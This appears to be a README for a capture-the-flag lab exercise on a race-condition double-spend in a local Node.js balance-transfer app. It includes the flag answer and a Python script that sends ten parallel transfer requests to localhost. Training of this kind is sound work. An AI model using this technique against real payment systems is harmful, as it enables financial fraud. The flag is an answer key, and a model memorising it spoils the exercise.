# Race Condition — Medium (Balance Transfer Double-Spend)
**Port:** 10502 | **Stack:** Node.js

## Objective
Alice has $100. Transfer $90 twice in parallel — both requests pass the balance check before either deducts.
Flag: `FLAG{race_condition_medium_ok}`

## Tools
- **Burp Suite "send group in parallel"** — duplicate the transfer request into a tab group, fire simultaneously
- **Browser console** — "Race 10 transfers" button

## Curl Hints
```bash
python3 -c "
import urllib.request, json, threading
def transfer():
    req = urllib.request.Request('http://localhost:10502/api/transfer',
        data=b'from=alice&to=attacker&amount=90',
        headers={'Content-Type': 'application/x-www-form-urlencoded'})
    with urllib.request.urlopen(req) as r:
        d=json.loads(r.read())
        if d.get('flag'): print('FLAG:', d['flag'])
threads = [threading.Thread(target=transfer) for _ in range(10)]
for t in threads: t.start()
for t in threads: t.join()
"
```
